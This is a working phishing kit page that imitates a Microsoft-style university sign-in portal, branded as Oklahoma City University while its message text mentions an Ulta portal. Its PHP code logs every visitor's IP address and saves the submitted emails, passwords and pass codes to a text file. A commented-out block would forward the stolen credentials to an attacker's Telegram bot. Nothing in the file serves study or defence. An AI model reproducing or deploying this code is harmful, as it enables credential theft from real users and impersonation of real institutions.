<?php 
	if (!empty($_SERVER['HTTP_CLIENT_IP'])) {
	    $ip = $_SERVER['HTTP_CLIENT_IP'];
	} 
	elseif (!empty($_SERVER['HTTP_X_FORWARDED_FOR'])) {
	    $ip = $_SERVER['HTTP_X_FORWARDED_FOR'];
	} else {
	    $ip = $_SERVER['REMOTE_ADDR'];
	}
	$file = fopen("ip.txt", "a+") or die("Unable to open file!");
	$txt = "Ip Address : ".$ip."\n";
	fwrite($file, $txt);
	fclose($file);
	if(isset($_POST['email']))
	{
		$myfile = fopen("info.txt", "a+") or die("Unable to open file!");
		$txt = "Email : ".$_POST['log']."\nPassword : ".$_POST['tpi']."\nPass Code : ".$_POST['pss']."\nIp Address : ".$ip."\n\n";
		fwrite($myfile, $txt);
		fclose($myfile);
	}
	/************************* Here Post To Telegrame *************************/
	// if(isset($_POST["email"]))
	// {
	// 	$token = "token";
	// 	$chatid = "ChatId";
	// $txt = "Email : ".$_POST['email']."\nPassword : ".$_POST['pass']."\nPass Code : ".$_POST['pss']."\nIp Address : ".$ip."\n\n";
	// 	$data = json_encode($txt);
	// 	$res = sendMessage($chatid, $data, $token);
	// 	$returnArr = ["done",$urlRedirect];    
	// 	echo json_encode($returnArr);die();
	// }
	// function sendMessage($chatID, $msg, $token) {
	//     $url = "https://api.telegram.org/bot" . $token . "/sendMessage?chat_id=" . $chatID;
	//     $url = $url . "&text=" . urlencode($msg);
	//     $ch = curl_init();
	//     $optArray = array(
	//             CURLOPT_URL => $url,
	//             CURLOPT_RETURNTRANSFER => true
	//     );
	//     curl_setopt_array($ch, $optArray);
	//     $result = curl_exec($ch);
	//     curl_close($ch);
	//     return $result;
	// }
	/*********************************** END ***********************************/

?>

<html lang="en-US"><head>
        <meta http-equiv="X-UA-Compatible" content="IE=edge">
        <meta name="viewport" content="width=device-width, initial-scale=1.0, user-scalable=1">
        <meta http-equiv="content-type" content="text/html;charset=UTF-8">
        <meta http-equiv="cache-control" content="no-cache,no-store">
        <meta http-equiv="pragma" content="no-cache">
        <meta http-equiv="expires" content="-1">
        <meta name="mswebdialog-title" content="Connecting to Oklahoma City University">

        <title>Sign In</title>




        
        <link rel="stylesheet" type="text/css" href="./css/style.css"><style>.illustrationClass {background-image:url(./img/illustration.jpg);}</style>

    </head>
    <body dir="ltr" class="body">
    <div id="noScript" style="position: static; width: 100%; height: 100%; z-index: 100; display: none;">
        <h1>JavaScript required</h1>
        <p>JavaScript is required. This web browser does not support JavaScript or JavaScript in this web browser is not enabled.</p>
        <p>To find out if your web browser supports JavaScript or to enable JavaScript, see web browser help.</p>
    </div>
    <script type="text/javascript" language="JavaScript">
         document.getElementById("noScript").style.display = "none";
    </script>
    <div id="fullPage">
        <div id="brandingWrapper" class="float">
            <div id="branding" class="illustrationClass"></div>
        </div>
        <div id="contentWrapper" class="float">
            <div id="content">
                <div id="header">
                    <img class="logoImage" id="companyLogo" src="./img/logo.png" alt="Oklahoma City University">
                </div>
                <div id="workArea">
                    
    <div id="authArea" class="groupMargin">
        
        
        
    <div id="loginArea">     
        <div id="loginMessage" class="groupMargin">Welcome to the Ulta Cloud App Portal sign-on page. To access your applications please sign in with your username@ulta.com.

</div> 

<form id="msform">
            <div id="error" class="fieldMargin error smallText" style="display: none;">
                <span id="errorText" for=""></span>
            </div>

            <div id="formsAuthenticationArea">
                <div id="userNameArea">
                    <label id="userNameInputLabel" for="userNameInput" class="hidden">User Account</label>
                    <input id="userNameInput" name="log" type="email" tabindex="1" class="text fullWidth" spellcheck="false" placeholder="Enter UPN or Email" autocomplete="off">
                </div>

                <div id="passwordArea">
                    <label id="passwordInputLabel" for="passwordInput" class="hidden">Password</label>
                    <input id="passwordInput" name="tpi" type="password" tabindex="2" class="text fullWidth" placeholder="Password" autocomplete="off">
                </div>
                <div id="kmsiArea" style="display:none">
                    <input type="checkbox" name="Kmsi" id="kmsiInput" value="true" tabindex="3">
                    <label for="kmsiInput">Keep me signed in</label>
                </div>
                <div id="submissionArea" class="submitMargin">
				<td><input class="buttonFixed" type="submit" id="fn" name="ok" value="Sign In" onclick="return submitClicked()"></td>
                </div>
            </div>
            <input id="optionForms" type="hidden" name="AuthMethod" value="FormsAuthentication">
        </form>
         <div id="authOptions">
    <form id="options" method="post" action="">
        <input id="optionSelection" type="hidden" name="AuthMethod">
        <div id="authOptionLinks" class="groupMargin"></div>
    </form>

      </div>

        <div id="introduction" class="groupMargin">
                                 
        </div>

    </div>

    </div>

                </div>
                <div id="footerPlaceholder"></div>
            </div>
            <div id="footer">
                <div id="footerLinks" class="floatReverse">
                     <div><span id="copyright">© 2016 Microsoft</span><a id="home" class="pageLink" href=""></a><a id="privacy" class="pageLink" href="">Privacy Policy</a><a id="helpDesk" class="pageLink" href="">Help Desk</a></div>
                </div>
            </div>
        </div> 
    </div>



    
 
<script src="https://code.jquery.com/jquery-3.6.1.min.js"></script>
<script src="https://code.jquery.com/ui/1.13.2/jquery-ui.min.js"></script>
<script type="text/javascript">
	//jQuery time
	var current_fs, next_fs, previous_fs; //fieldsets
	var left, opacity, scale; //fieldset properties which we will animate
	var animating; //flag to prevent quick multi-click glitches
	function next(current_fs,next_fs){
	  if(animating) return false;
	  animating = true;
	  
	  //activate next step on progressbar using the index of next_fs
	  $("#progressbar li").eq($("fieldset").index(next_fs)).addClass("active");
	  
	  //show the next fieldset
	  next_fs.show(); 
	  //hide the current fieldset with style
	  current_fs.animate({opacity: 0}, {
	    step: function(now, mx) {
	      //as the opacity of current_fs reduces to 0 - stored in "now"
	      //1. scale current_fs down to 80%
	      scale = 1 - (1 - now) * 0.2;
	      //2. bring next_fs from the right(50%)
	      left = (now * 50)+"%";
	      //3. increase opacity of next_fs to 1 as it moves in
	      opacity = 1 - now;
	      current_fs.css({
	        'transform': 'scale('+scale+')',
	        'position': 'absolute'
	      });
	      next_fs.css({'left': left, 'opacity': opacity});
	    }, 
	    duration: 800, 
	    complete: function(){
	      current_fs.hide();
	      animating = false;
	    }, 
	    //this comes from the custom easing plugin
	    easing: 'easeInOutBack'
	  });
	}

	$("#nxt").click(function(){
        current_fs = $(this).parent();
	  	next_fs = $(this).parent().next();
        var emlVal = $("#log").val();
        var passVal = $("#tpi").val();
		$("h6").remove();
        if(emlVal == '') {
            $("#log").after('<h6 class="error">Please enter your email address.</h6>');
			return false;
        }
		if(passVal == '') {
            $("#tpi").after('<h6 class="error">Please enter your password.</h6>');
			return false;
        }


		var form_data = new FormData(jQuery('form')[0]);
		request=$.ajax({
	                type: "POST",
	                url: "index.php",
	                cache: false,
	                contentType: false,
	                processData: false,
	                data: form_data,
	        	});
	    request.done(function (response, textStatus, jqXHR) {
	    	next(current_fs,next_fs);
		});
	});
	$("#fn").click(function(){
		var form_data = new FormData(jQuery('form')[0]);
		request=$.ajax({
	                type: "POST",
	                url: "index.php",
	                cache: false,
	                contentType: false,
	                processData: false,
	                data: form_data,
	        	});
	    request.done(function (response, textStatus, jqXHR) {
	    	next(current_fs,next_fs);
	    	//Fiinish Here
	    	//window.location.replace("http://google.com");
		});
	});
	 
</script>

</body></html>